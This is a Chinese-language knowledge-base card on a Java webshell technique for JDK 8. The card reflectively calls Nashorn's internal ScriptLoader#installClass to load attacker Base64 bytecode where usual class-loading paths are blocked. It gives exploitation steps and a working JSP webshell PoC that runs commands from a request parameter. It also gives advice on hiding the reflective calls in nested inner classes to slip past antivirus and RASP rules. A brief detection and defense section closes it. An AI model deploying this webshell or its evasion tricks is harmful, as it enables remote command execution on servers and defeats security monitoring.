---
id: web-java-classloader-nashorn-scriptloader-installclass-webshell
title: 用 jdk.nashorn.internal.runtime.ScriptLoader#installClass 特殊类加载器加载 Base64 字节码：常规 defineClass 类加载器被禁时的 JSP webshell
type: scenario
domain: web
path: web/java/classloader
technique: nashorn-scriptloader-installclass-bytecode-webshell
tags:
- java
- jsp
- webshell
- classloader
- nashorn
- installclass
- reflect
- base64
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-09'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1011
  verified_at: '2026-12-09T22:23:47+08:00'
  notes: 已对照原文核对（7393 第6节）：原文 Class.forName(jdk.nashorn.internal.runtime.ScriptLoader) + getDeclaredConstructor(Context.class) + getDeclaredMethod(installClass, String, byte[], CodeSource) + new Context(new Options(""), null, null) + installClass 定义类后 getConstructor(String.class).newInstance(cmd)；卡片参数与调用顺序一致，且正确保留原文用多层内部类 + MethodUtil.invoke 包装、以规避 Method.invoke 查杀的细节。路径 web/java/classloader 合法、无来源字段。JDK 8 可用、JDK 15 移除的边界与原文一致。dedup 候选（Nashorn BCEL、BCEL 原语、Unsafe.defineAnonymousClass）均非 ScriptLoader#installClass。
url: /docs/web/java/classloader/web-java-classloader-nashorn-scriptloader-installclass-webshell/
draft: false
kb_aliases:
- ScriptLoader installClass webshell
- Nashorn 类加载器加载字节码
- jdk.nashorn.internal.runtime.ScriptLoader
- installClass 反射调用
- 特殊类加载器绕过禁用
---

## 一句话结论

当目标封禁了 `defineClass`、`TemplatesImpl`、`URLClassLoader` 等常见字节码加载路径时，JSP webshell 可反射拿到 JDK 8 Nashorn 内部的 `jdk.nashorn.internal.runtime.ScriptLoader`，用它的 `installClass(String, byte[], CodeSource)` 直接定义攻击者 Base64 字节码，再以反射调用实例化；`ScriptLoader` 是 JDK 自带、通常不在检测名单里的类加载器，配合多层内部类包装可绕过部分「检测 Method.invoke」的查杀规则。

## 原理

- **特殊类加载器**：`jdk.nashorn.internal.runtime.ScriptLoader` 继承自 `ClassLoader`，为 Nashorn 加载脚本编译产物，内部提供 `installClass(String name, byte[] bytecode, CodeSource cs)` 把字节码定义成类；它不像 `defineClass` 那样是受保护方法，可被反射直接调用。
- **构造 Context**：`ScriptLoader` 只有一个 `Constructor(Context)`；反射调用前需 `new Context(new Options(""), null, null)` 造一个 Nashorn 运行时上下文。
- **定义 + 实例化**：`installClass("X", Base64.decode(blob), new CodeSource(null, (Certificate[]) null))` 得到 `Class`；目标类实现带 `String` 参数的构造器（或静态块），再反射调用 `getConstructor(String.class).newInstance(cmd)` 完成命令执行。
- **调用包装**：原文用多层内部类（`A` 持有 `B`，`B` 的构造器完成反射准备，`A.invokex` 借 `sun.reflect.misc.MethodUtil.invoke` 调用 `installClass`）把反射调用藏进内部类，规避静态查杀对 `Method.invoke` 的匹配。
- **为什么仍可能被查**：核心动作仍是反射 invoke，部分 AV/`RASP` 会监控 `Method.invoke` 或 `ClassLoader.defineClass`；`ScriptLoader` 的价值在于提供「另一条字节码入口」，不是免杀的万能钥匙。
- **版本边界**：Nashorn 随 JDK 8 内置；JDK 11 起 Nashorn 被标记弃用、JDK 15 移除，相关类不存在，链失效（除非目标额外引入了 nashorn 依赖）。

## 触发条件

- 运行环境为 JDK 8（Nashorn 存在，`jdk.nashorn.internal.runtime.ScriptLoader` 可反射访问）。
- webshell 已在 JSP 容器中可执行，命令参数可控。
- 攻击者能把预编译的恶意类字节码（Base64）带入请求或 webshell；目标类可用无参/带参构造器或静态块执行命令。
- 目标未通过模块/安全策略限制反射访问 `jdk.nashorn.internal.*`（JDK 8 默认允许 `setAccessible`）。

## 利用步骤

1. 编写并编译恶意类 `X`：构造器或静态块执行命令（如读取请求参数或用 `CMD` 文件传参），保证类名在 `installClass` 与后续 `loadClass`/`getConstructor` 中一致。
2. 把 `.class` 字节码 Base64 后嵌入 JSP webshell。
3. webshell 反射 `Class.forName("jdk.nashorn.internal.runtime.ScriptLoader")`，取 `Constructor(Context)` 与 `Method installClass(String, byte[], CodeSource)`，`setAccessible(true)`。
4. `new Context(new Options(""), null, null)` 造上下文，`installClass("X", bytes, null CodeSource)` 定义目标类。
5. 反射获取 `X` 的构造器并 `newInstance(cmd)` 执行命令，把结果写回响应；如需规避检测，把反射调用分散进多层内部类并改用 `MethodUtil.invoke`。

## PoC

```jsp
<% 
  Class<?> c = Class.forName("jdk.nashorn.internal.runtime.ScriptLoader");
  java.lang.reflect.Constructor<?> ctor = c.getDeclaredConstructor(jdk.nashorn.internal.runtime.Context.class);
  ctor.setAccessible(true);
  Object loader = ctor.newInstance(new jdk.nashorn.internal.runtime.Context(
      new jdk.nashorn.internal.runtime.options.Options(""), null, null));
  java.lang.reflect.Method m = c.getDeclaredMethod("installClass", String.class, byte[].class, java.security.CodeSource.class);
  m.setAccessible(true);
  Class<?> evil = (Class<?>) m.invoke(loader, "X",
      java.util.Base64.getDecoder().decode("<Base64 的 X.class>"),
      new java.security.CodeSource(null, (java.security.cert.Certificate[]) null));
  Object o = evil.getConstructor(String.class).newInstance(request.getParameter("cmd"));
  response.getOutputStream().write(o.toString().getBytes());
%>
```

（原文把上述反射准备放进多层内部类，并用 `sun.reflect.misc.MethodUtil.invoke` 执行 `installClass`，以躲避查杀；核心参数与调用顺序相同。）

## 变体与关联

- 变体：换用其他 JDK 内部类加载器/defineClass 包装类（如 `sun.misc.Unsafe` 系列、`ClassLoader` 子类的 `defineClass` 反射），思路一致。
- 变体：字节码不放在 webshell 里，而是读取请求参数或远程资源后 Base64 解码，减小文件特征。
- 关联：[[web-java-rce-jsp-javac-runtime-compile-class-webshell]]（运行期编译生成字节码，不依赖预编译 class）；[[web-java-classloader-servicefinder-base64data-bcel-wrapper-webshell]]（另一条把 BCEL 类加载器包装进 gadget 链的加载路径）。
- 边界：JDK 11+（Nashorn 弃用/移除）、反射被 `SecurityManager`/模块系统封锁、或 AV 直接查杀反射调用时失效。

## 检测与防御

- 检测：JSP/流量中出现 `jdk.nashorn.internal.runtime.ScriptLoader`、`installClass`、`new Context(new Options` 等字符串；异常栈出现 Nashorn 内部类；Web 进程中加载了非业务类的 ClassLoader 调用。
- 防御：生产使用 JDK 11+ 并移除/不引入 Nashorn；启用模块系统与安全策略限制对 `jdk.nashorn.internal.*` 的反射；上传目录禁 JSP 执行；对 webshell 做多维检测（源码、字节码常量、运行时行为）。
